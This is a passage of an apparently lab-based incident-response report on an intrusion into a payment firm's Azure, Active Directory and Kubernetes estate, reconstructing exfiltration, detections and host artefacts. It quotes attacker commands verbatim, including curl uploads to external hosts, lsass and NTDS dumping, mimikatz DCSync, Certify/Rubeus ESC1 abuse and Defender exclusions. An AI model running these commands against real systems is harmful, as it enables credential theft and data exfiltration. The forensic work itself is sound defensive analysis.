- **Exfil volume reconciliation (this pass — closes F11 #7):** the Azure Application Gateway and IIS access logs agree at the edge — **~179 MiB served to the attacker** (AppGW `sentBytes` 187,528,687 B; IIS response body 186,922,321 B) over **137,329 requests**, driven by **`/uploads/kyc/CUS-777777/f.ASHX` = 151 MB served in 514 requests** (the `f.ASHX?p=…` file-read command channel), plus `mk.exe` 4.07 MB, `Certify.exe` 996 KB, `Rubeus.exe` 474 KB, `backups/mizanpay_db_2026-11-30.sql` 218 KB, `/admin/Default.aspx` 22.5 MB. Upload/ingress to the attacker: AppGW `receivedBytes` 37.1 MB vs IIS request body 27.1 MB (~10 MB edge-overhead gap). The single largest response seen is **NTDS.dit 100,663,523 B** (`f.ASHX?p=\\10.10.1.10\artx\ifm\Active Directory\ntds.dit`, 20:34:04). (`evidence/appgw_bytes.txt`, `evidence/iis_attacker_bytes.txt`, `evidence/exfil_bytes_reconciliation.txt`.)
- **Remote exfiltration detections (MDE):** "Remote exfiltration activity" fired on web01 (2,069 events) and lnx01 (T1041/T1048/T1567/T1570) — corroborating the exfil channel independently of the web logs (see F13).
- **Staged corpora (from `script95/99`):** `C:\CorpData\{Finance,HR,IT,Projects,Treasury}` (incl. `Q4-2026-budget.csv`, `vendor-payments-nov.csv`, `salaries-2026.csv`, `roadmap-2027.md`), `CorpData\Backups\k8s\mizan-core-etcd-2026-12-04.db`, `Finance_YearEnd_FY2025.zip`, `crm_full_export_2026-10-31.csv`, `ProgramData\MizanChain\records\*`, and `mizanpay Config_Backup` archives (`.env.production`, `connectionStrings.backup.config`, `payment-partners.json`, `session-signing.json`) were zipped/collected into `C:\Temp\artex_stage` and `C:\Temp\i267\loot` (`evidence/runcommand_decoded_payloads.txt`).
- **Dominant benign egress:** `es.agentic-ir.com`→`191.215.36.104` (Elastic/SOC), Defender EDR→`74.243.77.184`, Microsoft/bing endpoints.

**Assessment:** Confirmed exfiltration of the domain database (NTDS.dit, ~100 MB), domain credential hives, and all payment-service Kubernetes secrets to attacker-controlled infrastructure. **Confidence: High.**

---

## F9. Detection coverage and incident timeline (Objective 9)

**Evidence:** `security-alerts.ndjson` (965 alerts, 16 rule IDs), `derived/discovery.json`, this document's timeline.

- Alert volume by rule (from `security-alerts.ndjson`, `kibana.alert.rule.name`): egress-destination 504, k8s-egress 151, egress01-tamper 104, PKINIT 46, ADCS-tooling 41, own-public-IP 40, linux-cloud-auth 29, reserved-signins 13, ESC1-template-request 13, ESC1-san-mismatch 12, ESC1-chain 3, template-change 2 (plus smaller). These are the SIEM's detection rules, all keyed to the documented attack window.
- Detections **did fire** on the key techniques (ESC1, PKINIT, DCSync-adjacent, RunCommand, egress, k8s secret access).
- **The 965 lab alerts understate coverage: Microsoft Defender for Endpoint DID detect the stages the ELK rules missed.** `logs-microsoft_defender_endpoint.log` contains **239 unique window detections** (from ~145 k raw detection events) naming exactly the techniques absent from the 16-rule set: *"Azure RunScript used to deploy malicious code"* (2,860 events), *"Suspicious RunCommandExtension.exe behavior detected"*, *"Suspicious shell execution from database service"* (Postgres RCE), *"Possible web shell file and post-exploitation activity"* (4,649), *"Suspicious credential dump from NTDS.dit"*, *"Mimikatz credential theft tool"*, *"Active Directory Certificate Services attack tool activity"*, *"Kekeo/Ravartar/Rubeus"*, and the potato family (GodPotato/JuicyPotato/EfsPotato/SpoofPrnt). See **F13** (`evidence/mde_detections.jsonl`, `evidence/mde_detections.summary.txt`).
- **Coverage gaps observed (in the lab's 16 ELK rules):**
  - The `.jpg`/`.ASHX` upload bypass and web-shell command interface were only surfaced indirectly (no dedicated upload/web-shell rule appears among the 16 rules) — **but MDE flagged them** ("Possible web shell file and post-exploitation activity", "Possible web server post-exploitation activity").
  - The **Azure Run Command** abuse (1,646 actions) produced no ELK alert rule — **MDE flagged it** ("Azure RunScript used to deploy malicious code", "Suspicious RunCommandExtension.exe behavior detected").
  - `COPY … FROM PROGRAM` PostgreSQL RCE was visible in application-gateway/app-api logs but not flagged by an ELK rule — **MDE flagged it** ("Suspicious shell execution from database service").
  - The **kubelet API (10250) `/run` exec abuse** and **kubeconfig / service-account token reads** produced no dedicated ELK rule — **MDE flagged the lnx01 loader/exec chain** ("Suspicious process executed by a network service", T1190/T1505.003).
  - The ws01 `\IT\*` scheduled tasks were not flagged — **resolved as benign** (F6), no rule needed.
- **Detection ≠ prevention:** across the full MDE window, every detection carried `detectionStatus=Detected` and `action=null` — **zero** `Blocked`/`Quarantined`/`Remediated` events were recorded; the actor achieved every objective (see F13).
- **Timeline** is in `investigation/timeline.md`; alert-level detail remains in `security-alerts.ndjson`.

**Assessment:** The 16 lab rules covered the ADCS/kerberos/egress/cloud-signin phases but lacked rules for initial-access (upload/web-shell), RunCommand abuse, and DB-side RCE. **Microsoft Defender for Endpoint detected all of those stages** — the gap is *detection engineering in the SIEM*, not endpoint visibility, and critically **nothing was blocked** (all detections `Detected`, no prevention). **Confidence: High.**

---

## F10. Scope and impact summary

**Confirmed compromised / acted-on:**
- `web01` (10.10.1.20) — initial access, web shells, service-account execution, IMDS abuse.
- `dc01` (10.10.1.10) — LSASS/SAM/SECURITY/SYSTEM dump, NTDS.dit/IFM extraction, DCSync, PKINIT, `artx` share.
- `ca01` (10.10.1.25) — ESC1 certificate issuance, pass-the-ticket/DCSync.
- `ws02` (10.10.2.11) — mimikatz logonpasswords/cloudap/cache/tickets, SAM hive theft.
- `ws04` (10.10.2.13) — lateral movement to dc01 `artx` share with recovered creds.
- `ws01` (10.10.2.10) — payload staging; `\IT\*` tasks **benign** (F6).
- `lnx01` (10.10.1.30) — **PostgreSQL `COPY FROM PROGRAM` RCE (postgres UID)**, kubelet 10250 abuse, k8s secret harvest, kubeconfig read, LDAP recon, exfil staging.
- `k8s01`/`k8s02` (10.10.3.10/.11) — payment secrets; kubelet `/run` exec target; egress to C2 from k8s02.
- Azure/Entra tenant — GA role escalation, app backdoor, RunCommand fleet abuse.
- `fs01` (10.10.1.15) and **all workstations `ws01`–`ws07`** — RunCommand executed as SYSTEM **fleet-wide** via the `MizanPay-Deploy` SP; the decoded script bodies (F12) show LDAP recon (`script29/30`) and browser/DPAPI credential theft (`script33–46`) ran across **ws03–ws07**, and ws02 was the primary mimikatz/DPAPI target.

**Accounts:**
- Compromised/recovered: `svc_settle`, `adm.r.cruz`, `svc_deploy`, `helpdesk.temp`, `krbtgt` (via DCSync), `MizanPay-Deploy` SP, `payments/deployer` KSA.
- Entra: `Helpdesk Temp` and `Renzon Cruz (admin)` added to Global Administrator; `SIM-Vendor Cloud Backup Connector` app backdoored.

**Exposed secrets:** NTDS.dit, krbtgt/domain hashes, SAM/SECURITY/SYSTEM, lsass.dmp, 9 payment k8s secrets, LDAP directory dump.

---

## F11. Evidence gaps / limitations

**Closed this pass:**
1. **Helpdesk.temp origin — RESOLVED.** The account is **environment-provisioning, not attacker-created**: the Run Command script `Script_mzc-ad-populate_0.ps1` ran `New-ADUser`/`Set-ADUser` on dc01 at **2026-12-04T23:49:09Z**, writing the password **in cleartext** into the AD `Description` attribute (`"Contractor onboarding - temp pwd Spring2026# (change after first login)"`). Entra provisioning synced the same attribute at **2026-12-06T17:28:58Z**. The actor's LDAP recon (`/tmp/ld.py`, which loads `description`/`info`) then read it; the attacker first uses `helpdesk.temp:Spring2026#` via ROPC/ld.py in-window. (`evidence/helpdesk_temp_origin.txt`; `logs-mizan_dc.powershell_classic` L25899/L53538/L54614, `_id AaJGONS-1sivR8VBv_xZ`, `AaJGNdS-1sivR8M9J2Tp`; `logs-azure.provisioning` `_id AaJMadS-1sivRz9QtOEs`.) **Assessment: credential found in cleartext in the directory — not brute-forced. Confidence: High.**
2. **fs01/ws03–ws07 "acted-on" outcome — RESOLVED.** The decoded RunCommand **script bodies** (`logs-windows.powershell_operational` 4104) show exactly what ran on each host: LDAP/DirectorySearcher recon (`script29/30`), ADCS ESC1 (`script31/36`), and **browser/DPAPI/Edge credential theft uploaded to the web shell** (`script33–46` on ws01–ws07) — i.e. acted-on **and** credential-harvested. See **F12/F14**.
3. **ws01 `\IT\*` tasks — RESOLVED as benign** (F6).
4. **Exfil byte counts — RECONCILED.** AppGW and IIS agree at ~179 MiB out / 27–37 MiB in; the AppGW `null`-size concern is immaterial (F8). See `evidence/appgw_bytes.txt`, `evidence/iis_attacker_bytes.txt`.
5. **Defender blocked-vs-successful — RESOLVED (partly).** Across the full MDE window there are **only `Detected`/`None` detectionStatus values and no non-null `action`** — i.e. **no prevention events were recorded**. Several on-host mimikatz runs still returned "Access is denied" in their own stdout (a runtime failure, captured in `script` output, not a recorded block). See F13.
6. **Detection coverage — REASSESSED.** MDE detected initial-access, RunCommand, Postgres RCE, kubelet/loader, browser-cred theft and ADCS tooling; the gap was in the SIEM rule set, not endpoint telemetry (F9/F13).

**Residual / by-design limitations:**
7. **Kubeconfig hardening is out of scope** (why a world-readable deployment kubeconfig sits on the DB host) — a control gap, not an evidentiary one.
8. **Velociraptor** traffic (03:17–03:23) is IR collection (post-window), not attacker activity.
9. **No DNS/AD-audit coverage** during the core window (`logs-mizan_dc.dns_audit` ends 18:49Z) — DNS-tunnel detection is not possible from this dataset.
10. **`logs-mizanpay.app`** has no incident-window data (ends 2026-11-30); `logs-azure.provisioning` has 0 window records (only the 12-05 logical pre-stage).
11. **TTP-level uncertainty only:** precise on-host success of each `lsadump`/`esentutl` variant (parsing of dumped `.txt`/`.dmp` is not possible from telemetry), and whether every staged archive in F8 actually egressed (the edge shows 179 MiB served, dominated by `f.ASHX`).

---

## F12. Azure Run Command — the operator's fleet-wide playbook (NEW)

**Evidence:** `evidence/runcommand_scripts.jsonl` (690 script-block executions, 100 distinct `scriptNN` actions), `evidence/runcommand_playbook.txt`, `evidence/runcommand_catalog.txt`, `evidence/runcommand_decoded_payloads.txt`, `logs-windows.powershell_operational` (4104), `logs-azure.activitylogs` (`RUNCOMMAND/ACTION`).

The actor did **not** move laterally host-to-host; instead the compromised **`MizanPay-Deploy` service principal (Virtual Machine Contributor)** issued **Azure Run Command** actions that delivered a PowerShell script (`C:\Packages\Plugins\Microsoft.CPlat.Core.RunCommandWindows\1.1.23\Downloads\scriptNN.ps1`) to **every VM**, executing as **`MIZAN\SYSTEM`**. The 690 captured script-block bodies reconstruct the entire campaign — a management-plane TTP (T1651) that needs no local credentials and leaves no SMB/WinRM trail. Each `scriptNN.ps1` typically base64-writes its real payload to `C:\Temp\job.ps1` and executes it (`& powershell -NoProfile -ExecutionPolicy Bypass -File C:\Temp\job.ps1`), giving a two-stage loader:

| Phase | Scripts (first exec) | Hosts | What it did |
|---|---|---|---|
| Egress + staging probe | `script3` (18:00:13) | dc01, fs01, web01 | `curl.exe --resolve artex.agenticir.si:443:37.27.52.19 … -F file=@C:\Temp\artex_stage\probe.txt -X POST https://artex.agenticir.si/api/workspace/upload?path=tasks/13/i172/exfil` — **explicit file exfil to the C2 upload API** |
| AD Connect / SCIM recon | `script4–12` (18:01–18:08) | dc01, fs01, web01 | `TrustSettings.xml`, provisioning-agent trace logs, `Microsoft.SCIM.Provisioning.Setup.msi` presence/hash/version, `WindowsInstaller.Installer` MSI-table dump (hunting the connector/`pap_connector_lib`) |
| Credential theft (domain) | `script14` (18:27), `script19` (20:25) | dc01, fs01, web01 | base64 `pth.bat` (**pass-the-hash DA marker** → `\\dc01\C$\Windows\Temp\artex_da_marker.txt`, `sc \\dc01 query`, `reg query \\dc01\…`); `reg save hklm\{sam,security,system}`; `rundll32 comsvcs.dll MiniDump lsass`; `ntdsutil … ifm create full`; `net share artx=… /grant:Everyone,READ` |
| ADCS ESC1 → PKINIT | `script21–25`, `script31/36` | ca01, dc01, fs01, web01, ws03–ws07 | download `Certify.exe`/`Rubeus.exe`/`mk.exe` from `http://10.10.1.20/uploads/kyc/CUS-777777/`; `Certify request --template MizanVPNUser --subject CN=adm.r.cruz --username svc_settle --password … --output-pem`; `certutil -MergePFX`; `Rubeus asktgt /certificate:ad.pfx /password:Pfx123! /ptt`; `klist`; `mk.exe lsadump::dcsync /user:krbtgt /user:adm.r.cruz`; writes `\\dc01\C$\Windows\Temp\artex_esc1_marker*.txt` |
| LDAP directory dump | `script29/30` (18:12) | **all 8 hosts** | `DirectorySearcher` dumping **`sAMAccountName, userPrincipalName, description, info, scriptPath, comment, url, mail, ms-Mcs-AdmPwd`** for users+computers (this is what read `helpdesk.temp`'s plaintext password — F11#1) |
| Browser/DPAPI cred theft | `script33–46` (21:02–21:18) | **ws01–ws07** (+ dc01/fs01) | copies `Edge\User Data\{Local State,Login Data,Cookies,Web Data,Preferences}`, `AppData\Roaming\Microsoft\Protect\<SID>`, `AppData\{Local,Roaming}\Microsoft\Credentials`, `UsrClass.dat`, `Vault`, `OneDrive` → `C:\Temp\loot\…`, renames to `i230_<ws>__…` and uploads via `put.ASHX` |
| Mimikatz / LSASS / hives | `script58/66/67/69/72/73/84–91` (18:11–20:07) | ws02 (+fs01, ws01) | `Add-MpPreference -ExclusionProcess mk2.exe`; `mk2.exe sekurlsa::logonpasswords|cloudap|tickets /export`, `lsadump::cache`; `comsvcs.dll MiniDump`; `reg save`; C# `MiniDumpWriteDump`/`SeDebugPrivilege` variants (AV-evasion retries) |
| M365 / Entra abuse | `script49–65`, `script96` | fs01, ws02 (+web01) | ROPC token for `helpdesk.temp`/`adm.r.cruz`; **`POST /applications/5e40f32a-…/addPassword` (SIM-Vendor app) → `pentest-i251`**; client-credentials app token; enumerate users/drive/SharePoint/groups; hunt CEO mailbox |
| Corporate data staging | `script95/98/99` (20:09–20:11) | fs01, web01 | copy `C:\CorpData\{Finance,HR,IT,Projects,Treasury}`, `mizan-core-etcd-2026-12-04.db`, `Finance_YearEnd_FY2025.zip`, `crm_full_export_2026-10-31.csv`, `ProgramData\MizanChain\records\*`, `kyc`/`exports` zips; read `mizanpay-config-backup-20251205.zip` (`.env.production`, `connectionStrings`, `payment-partners.json`, `session-signing.json`) |
| SMB share sweep | `script0–2`, `script16/17/18` | fs01, web01, dc01 | `New-SmbMapping -RemotePath \\127.0.0.1\{IT,HR,Projects}` as `svc_settle`; copy `pap_connector_lib.dll` to `\\10.10.1.15\C$\Temp\pap`; map `\\10.10.1.10\{C$,SYSVOL,ADMIN$}` as `adm.r.cruz`; copy dc01 `AzureData\{bootstrap.ps1,CustomData.bin}`, Panther/Sysprep unattend files into `C:\inetpub\mizanpay\uploads\kyc\CUS-777777\ad\` |

Distinct RunCommand actions per host — **fs01 100, dc01 49, web01 47, ws02 45, ws04 19, ws01 18, ws03 18, ca01 13, ws05 12, ws07 11, ws06 9** — i.e. **every VM** (`all 11 hosts`) received attacker-issued SYSTEM commands.

**Assessment:** The entire AD/K8s/Entra compromise and data theft was orchestrated from the Azure **management plane** by the `MizanPay-Deploy` SP; Azure Run Command is the single most consequential (and least-detected-in-SIEM) technique in this intrusion. **Confidence: High.**

---

## F13. Microsoft Defender for Endpoint — detections, tooling, and (absent) blocks (NEW)

**Evidence:** `evidence/mde_detections.jsonl` (239 unique window detections from 322,818 MDE docs), `evidence/mde_detections.summary.txt`, `evidence/mde_highlights.txt`, `evidence/mde_status_analysis.txt`; stream `logs-microsoft_defender_endpoint.log` (feed `@timestamp` is ingest time ~2026-12-07T12:xx; true event time is `event.created`/`process.start`).

**Why this matters:** the lab's 965 ELK alerts (16 rules) named none of the initial-access, RunCommand, DB-RCE, or web-shell activity. MDE **did** detect every one of those stages on the endpoint. The visible corpus is **`Detected` only** — `evidence/mde_status_analysis.txt` shows **`detectionStatus` ∈ {Detected 124,124 / None 21,266}** across 145,390 in-window docs, **`action=null` for every single row, and no `Blocked`/`Quarantined`/`Remediated` status** — i.e. **detection without prevention**.

**Named attacker tools/stages MDE caught (absent from the 16 lab rules):**

| MDE message | Hosts | Tool / command (sample) |
|---|---|---|
| Azure RunScript used to deploy malicious code | web01, dc01, ca01 | `powershell -ExecutionPolicy Unrestricted -File script36.ps1` |
| Suspicious RunCommandExtension.exe behavior detected | dc01, ws03 | `ntdsutil.exe "ac i ntds" ifm "create full C:\Temp\artx\ifm" q q` |
| Suspicious shell execution from database service | lnx01 | `postgres: 16/main: mizanpay_app … COPY … FROM PROGRAM` |
| Possible web shell file and post-exploitation activity | web01 | `cmd.exe /c whoami` |
| Possible web server post-exploitation activity | web01 | `mizanpay.publishsettings` |
| Remote exfiltration activity | lnx01 | `curl -sSf -F "doc=@-;filename=lnx_v3.txt" http://20.240.246.0/kyc/Upload.aspx` |
| Suspicious ADCS hack tool / 'Ravartar' (Certify) | web01, dc01 | `Certify.exe find /vulnerable …` / `Certify.exe request --template MizanVPNUser --subject CN=adm.r.cruz` |
| Possible use of the Rubeus kerberoasting tool / 'Kekeo' | web01, dc01, ca01 | `Rubeus.exe asktgt /user:adm.r.cruz /certificate:C:\Temp\ad.pfx …` |
| Mimikatz credential theft tool / 'Mimikatz' on a DC | web01, dc01, ca01, ws02 | `mk.exe "lsadump::dcsync /user:krbtgt /authuser:svc_settle …"` |
| Suspicious credential dump from NTDS.dit / Ntdsutil collecting AD information | dc01 | `ntdsutil.exe … ifm create full C:\Temp\artx\ifm` |
| Suspicious access to LSASS service / Process memory dump | dc01, web01 | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 952 C:\Temp\artx\lsass.dmp full` |
| Credential Dumping Via Esentutl | ws02 | `esentutl.exe /y /vss C:\Windows\System32\config\SYSTEM /d SYSTEM\SYSTEM.hiv` |
| Sensitive info theft via SAM / Reading files from volume shadow copies | ws02, ws03 | `SAM`, `SYSTEM` (VSS) |
| Possible theft of passwords and other sensitive web browser information | ws02, ws03 | `copy /b /y "…\Edge\User Data\Default\Web Data" "C:\Temp\push\i230_ws02__…"` |
| **GodPotato** (`gp.exe`), **JuicyPotato** (`jp.exe`), **EfsPotato**, **SpoofPrnt** (`ps.exe`) | web01 | `gp.exe -cmd "cmd /c whoami > C:\Windows\Temp\o1.txt"`; `jp.exe -l 11111 -t * -p … -a "/c whoami > jpout.txt"` |
| Possible ongoing hands-on-keyboard activity (Cobalt Strike) | web01 | `jp.jpg` |
| Suspicious LDAP query / AD reconnaissance activities | dc01/lnx01 | DirectorySearcher LDAP dump (F12) |
| Defender detection bypass | ws03 | `mk.exe` (exclusion added via `Add-MpPreference`, F12) |
| Indication of Local Security Authority secrets theft | dc01 | `reg.exe query HKLM\SECURITY\Policy\Secrets` |
| Suspicious process executed by a network service | lnx01 | `sh -c 'base64 -d /tmp/ld.b64 > /tmp/ld.py …'` (T1190/T1505.003) |

**Assessment:** Endpoint visibility was strong — MDE independently corroborates the web shell, the Postgres RCE, the RunCommand fleet delivery, the ADCS/mimikatz/NTDS tooling, the browser/DPAPI credential theft, and the potato/privilege-escalation attempts, and it named the exact offensive tools. **But no detection converted to a block** (`action=null` everywhere), so the actor completed every objective. The detection gap in this intrusion was **SIEM engineering + response enablement**, not endpoint coverage. **Confidence: High.**

---

## F14. Fleet-wide browser / DPAPI credential theft (NEW)

**Evidence:** `evidence/runcommand_decoded_payloads.txt` (`script33`–`script46`, `script58/66/67/69/72/73`), `evidence/mde_highlights.txt` ("Possible theft of passwords and other sensitive web browser information", "Defender detection bypass", "Credential Dumping Via Esentutl"), streams `logs-windows.powershell_operational` (4104), `logs-microsoft_defender_endpoint.log`.

Beyond the domain-credential path (F4/F5), the actor ran a **systematic, per-workstation credential harvest** driven by RunCommand (F12) rather than hands-on roaming:

- **Targets:** **all interactive workstations `ws01`–`ws07`** (e.g. `ws01`=`r.cruz`, `ws02`=`a.berg`, `ws03`=`d.okafor`, `ws05`=`p.silva`, `ws06`=`o.haddad`, `ws07`=`l.mansour`) — every one in scope.
- **Artifacts stolen per host:** Edge `User Data\Default\{Login Data, Cookies, Web Data, Local State, Preferences}`, DPAPI master keys under `AppData\Roaming\Microsoft\Protect\<SID>`, `AppData\{Local,Roaming}\Microsoft\Credentials`, `UsrClass.dat`, `Vault`, plus `SAM`/`SYSTEM` hives (via `esentutl /vss` and VSS reads).
- **Staging/exfil pattern:** copied to `C:\Temp\push{,2,3}` / `C:\Temp\loot\<ws>` with a deterministic rename `i230_<wsNN>__<artifact>` and uploaded through the web shell `put.ASHX` (F1/F8).
- **Detection:** MDE flagged the browser-store copy on ws02/ws03 and the `esentutl` hive dump on ws02 ("Credential Dumping Via Esentutl"); ws03's `mk.exe` triggered "Defender detection bypass" — again **detected, never blocked**.

**Assessment:** This is an industrialised credential-harvest loop that scales the compromise beyond AD entirely — it exfiltrates **reusable browser sessions, cookies and saved passwords** for the whole user base, enabling downstream access to any third-party/SSO app those users touch. **Confidence: High.**

---

## Phase 9 — Host-triage (Velociraptor / KAPE) corroboration

The ELK streams (F0–F14) are the agent/forwarded view. Phase 9 analyses the **per-host endpoint triage** in `Forensics Triage/extracted/` (11 Windows KAPE + 5 Windows metadata + 4 Linux/k8s/egress collections — `evidence/triage_inventory.txt`) to validate the cloud view **on-disk** and to surface artefacts the forwarded telemetry did not carry.

---

## F15. Attacker tool execution confirmed on-disk (Prefetch + Amcache + Defender MPLog)

**Evidence:** `evidence/prefetch_tools.txt` (decoded `.pf` last-run FILETIMEs), `evidence/windows_amcache.txt` (regipy-parsed `Amcache.hve` InventoryApplicationFile), `evidence/dc01_defender_mplog.txt`, `evidence/windows_attacker_paths.txt` (MFT/USN).

- **dc01 (`10.10.1.10`) — the credential-theft hub.** Prefetch last-run: `RUNDLL32`/`SETHC`/`WEVTUTIL`, `NTDSUTIL` **20:25:02**, `RUBEUS` **21:04**, `CERTIFY` **21:02**, `MK.EXE` **21:04**, `CERTUTIL`, `FINDSTR`, `WSMPROVHOST` **2026-12-07T00:01:03**. Amcache: `wsmprovhost.exe` recorded **2026-12-07T00:00:19** (WinRM remote-exec of the final phase), plus `certutil.exe`/`findstr.exe`. Defender `MPLog` names the exact files with hashes at 20:57–21:00 (see F17).
- **web01 (`10.10.1.20`) — entry host.** Prefetch: `RUBEUS` 20:32, `CERTIFY` 20:38, `MK` 20:37, `CERTUTIL`, `SETHC`. **Amcache records `mk.exe` (sha1 `e3b6ea8c46fa831cec6f235a5cf48b38a4ae8d69`) executed 2026-12-06T19:59:52** — i.e. the attacker's Mimikatz-variant tool ran directly from the web-shell drop directory; the SYSTEM hive additionally contains the MuiCache/BAM path `\Device\HarddiskVolume3\inetpub\mizanpay\uploads\kyc\CUS-777777\mk.exe` and the Rubeus/Certify RAS-API keys `Certify_RASAPI32`/`Certify_RASMANCS` (SOFTWARE hive).
- **ca01 (`10.10.1.25`)** `RUBEUS` 21:10; **fs01 (`10.10.1.15`)** `CERTUTIL` 23:51, `SCHTASKS`, `SETHC`; **ws02** `MK` 22:02 + `ESENTUTL` 23:16; **ws01–07** `WHOAMI`/`REG`/`RUNDLL32`/`RUNCOMMANDEXTENSION`/`NET`. Activity spans 2026-12-05 → 2026-12-07.
- **Cross-host hash linkage:** `mk.exe` sha1 `e3b6ea8c46fa831cec6f235a5cf48b38a4ae8d69` / sha2 `61c0810a23580cf492a6ba4f7654566108331e7a4134c968c2d6a05261b2d8a1` appears on **both** web01 (Amcache) and dc01 (`C:\Temp\mk.exe`, MPLog) — the same binary moved laterally. Rubeus sha2 `aaeb69f93cfbbcb481b50157531d1f8a38fb13723262d49fe3a945361ba5a8b1`, Certify sha2 `19f8744d31864991d5312abbc53a1706fd13e0a227fc42bccf6060b35bd8f5ec`.

**Assessment:** On-disk execution artefacts independently reproduce the ELK process-level story (F2/F4/F5/F13) and prove the tools were **executed on the endpoints**, not merely downloaded. **Confidence: High.**

---

## F16. Exfiltration staging reconstructed from MFT/USN (file-creation timeline)

**Evidence:** `evidence/windows_file_timeline.txt` (17,954 rows), `evidence/windows_attacker_paths.txt` (per-host families with first/last create time), `evidence/windows_registry_persistence.txt`.

The NTFS `$MFT` (SI `Created0x10`) and `$UsnJrnl` give a **per-host on-disk staging timeline** that the network telemetry could only infer:

| Host | Staging path | Files | Window (UTC) | Meaning |
|------|--------------|-------|--------------|---------|
| web01 | `C:\inetpub\mizanpay\uploads\kyc\CUS-777777\` | 4,983 | 12-06 19:36 → 23:57 | web-shell drop dir + stolen-file upload staging |
| web01 | `C:\Temp\artex_stage\` | 198 | 12-06 20:11 → 20:16 | `CorpData\*`, `Records\*` corporate-data staging |
| web01 | `C:\Temp\treasury\Settlements\` | 1,919 | 12-04 → 12-06 20:30 | copy of the settlement/batch data for exfil |
| fs01 | `C:\Temp\i267\` | 1,517 | 12-06 23:47 → 23:58 | `i267` loot drop (incl. `ropc.json` — ROPC cred) |
| fs01 | `C:\CorpData\Treasury\Settlements\` | 467 | 12-04 → 12-07 03:05 | authoritative settlement source |
| **ws02** | `C:\Temp\loot\` | **33,044** | 12-05 07:12 → 12-06 23:23 | largest per-user browser/DPAPI loot set |
| ws01 | `C:\Temp\push\` | 3,286 | 12-06 22:48 → 22:52 | `i237_ws01__*` browser-profile push |
| ws03 | `C:\Temp\loot\` | 436 | 12-05 → 12-06 23:25 | loot staging |
| ws04/05/06/07 | `C:\Temp\push2\` | 139–252 | 12-06 22:51 → 22:52 | `i230_*` push |
| dc01 | `C:\Temp\artx\`, `C:\Temp\ad.pem` | 84 / 20 | 12-06 20:25 → 21:05 | NTDS/PKINIT tooling + cert |
| dc01 | `C:\Windows\Temp\artex_esc1_marker{,2}.txt` | 14 | 12-06 20:54 → 20:57 | operator success markers (ESC1) |
| ca01 | `C:\Temp\adm.kirbi` | 5 | 12-06 21:09 | **Kerberos ticket extracted after ESC1/PKINIT** |

**Assessment:** The disk timeline pins the **exfiltration staging to 2026-12-06 19:36 → 23:58**, with the settlement data (`C:\CorpData\Treasury\Settlements`) as the crown-jewel target and the `i230/i237/i267` per-user loot as the credential haul — corroborating and dating F8/F14. **Confidence: High.**

---

## F17. Defender **detected the attacker's tooling on dc01 — and did not act** (on-host proof)

**Evidence:** `evidence/dc01_defender_mplog.txt` (`Mizan-dc01-kape-20261207/.../Windows Defender/Support/MPLog-20261112-173831.log`, 1,961,358 B), `evidence/windows_registry_persistence.txt`.

- **2026-12-06T20:57:09.507** — `SDN:Issuing SDN query for \\?\C:\Temp\Rubeus.exe` (sha1 `e0abc7b6cd708ba0b45666f12f1a295895d3f000`).
- **2026-12-06T20:57:12.180** — `SDN:Issuing SDN query for \\?\C:\Temp\mk.exe` (sha1 `e3b6ea8c…`, sha2 `61c0810a…`).
- **Threat classification present:** `Threat Name:HackTool:Win32/Mimikatz!pz` for the `mk.exe` resource, alongside `Resource Path` entries for `C:\Temp\{Rubeus.exe,Certify.exe,mk.exe,ad.pem}` and `C:\Windows\Temp\artex_esc1_marker{,2}.txt`.
- **2026-12-06T21:00:52.801 / 21:00:59.306** — further SDN queries for `C:\Temp\Certify.exe` (sha1 `b6909bf9a414c68d1863ea100aac2ccebcd9b089`) and `C:\Temp\Rubeus.exe`.
- **ASR was in Audit, not Block:** the "Block credential stealing from lsass.exe" rule loads with `State=2`/`Action: AUDIT`; every `ASR Notification` in the window is `Action: AUDIT … Persisted: y` (e.g. 2026-12-04T23:45). `MPDetection-*.log` contains only service-start/version lines — **no quarantine, `Threat:0,0,0`**.

**Assessment:** This is the on-host counterpart to F13: Microsoft Defender for Endpoint/AV **signature-identified the actor's Mimikatz tool by name on the domain controller**, yet the platform was in passive/audit mode and the actor retained full control of dc01. **Confidence: High.**

---

## F18. Host event-log corroboration; dc01 `.evtx` collection gap

**Evidence:** `evidence/windows_evtx_scan.txt` (raw token presence per `.evtx`), `evidence/windows_evtx_attacker.txt` (strict record extraction), `evidence/ca01_cert_events.txt`.

- **dc01 has zero `.evtx` in its KAPE collection** (`evtx=0`) — a **collection gap**, not a log gap: dc01's Security/Sysmon/PowerShell events still reach ELK via the agent (`logs-system.security`, `logs-windows.sysmon_operational` both cover all 11 hosts). All other Windows hosts collected 195–204 `.evtx` each.
- **ca01 Security.evtx** records the **full ADCS ESC1 chain at host level** (`evidence/ca01_cert_events.txt`): four `4886`/`4887` request/issue pairs, all **Requester `MIZAN\svc_settle`**, template **`MizanVPNUser`**, `Process: Certify.exe`:
  - **RequestId=9** 2026-12-06T20:33:29 from **web01** — `Subject=CN=adm.r.cruz`, SAN `adm.r.cruz@corp.mizanchain.com`, Serial `2a00000009f29a0ff066b36792000000000009`.
  - **RequestId=10** 20:53:58 from **dc01** (Serial `…000a`); **RequestId=11** 21:00:53 from dc01 (Serial `…000b`).
  - **RequestId=12** 21:02:28 from dc01 — `Subject=CN=Renzon Cruz (admin)`, SAN `adm.r.cruz@mizanchain.com`, Serial `2a0000000c01842f3e7f6c3d4e00000000000c`.
  - The `4898` template object dump proves the misconfiguration: `MizanVPNUser` sets `msPKI-Certificate-Name-Flag = 0x1` (**`CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT`**) with `CT_FLAG_EXPORTABLE_KEY`, EKU Client Authentication, and an ACL allowing **`MIZAN\Domain Users` to Enroll** — i.e. any authenticated user can obtain a certificate for an arbitrary subject (ESC1).
  - The same log shows `mzcadmin` (SID `…-500`) performing CA key operations at 2026-12-05 13:06 via the **environment-provisioning** RunCommand `Script_mzc-ad-adcs_0.ps1` (`-AdminUser mzcadmin -AdminPassword …`) — i.e. `mzcadmin` is a **provisioned admin account**, later reused by the actor.
- Raw token scan confirms attacker artefacts are physically present in the endpoint logs: `Security.evtx`/`Sysmon`/`PowerShell` on web01/fs01/ca01/ws01–07 contain `CUS-777777`, `artex_stage`, `Rubeus`, `Certify.exe`, `mk.exe`, `MizanPay-Deploy`, `job.ps1`, `pp.exe/pp.jpg`, `svc_settle`, `adm.r.cruz`, and (web01) `artex.agenticir` / `37.27.52.19` (`evidence/windows_evtx_scan.txt`).

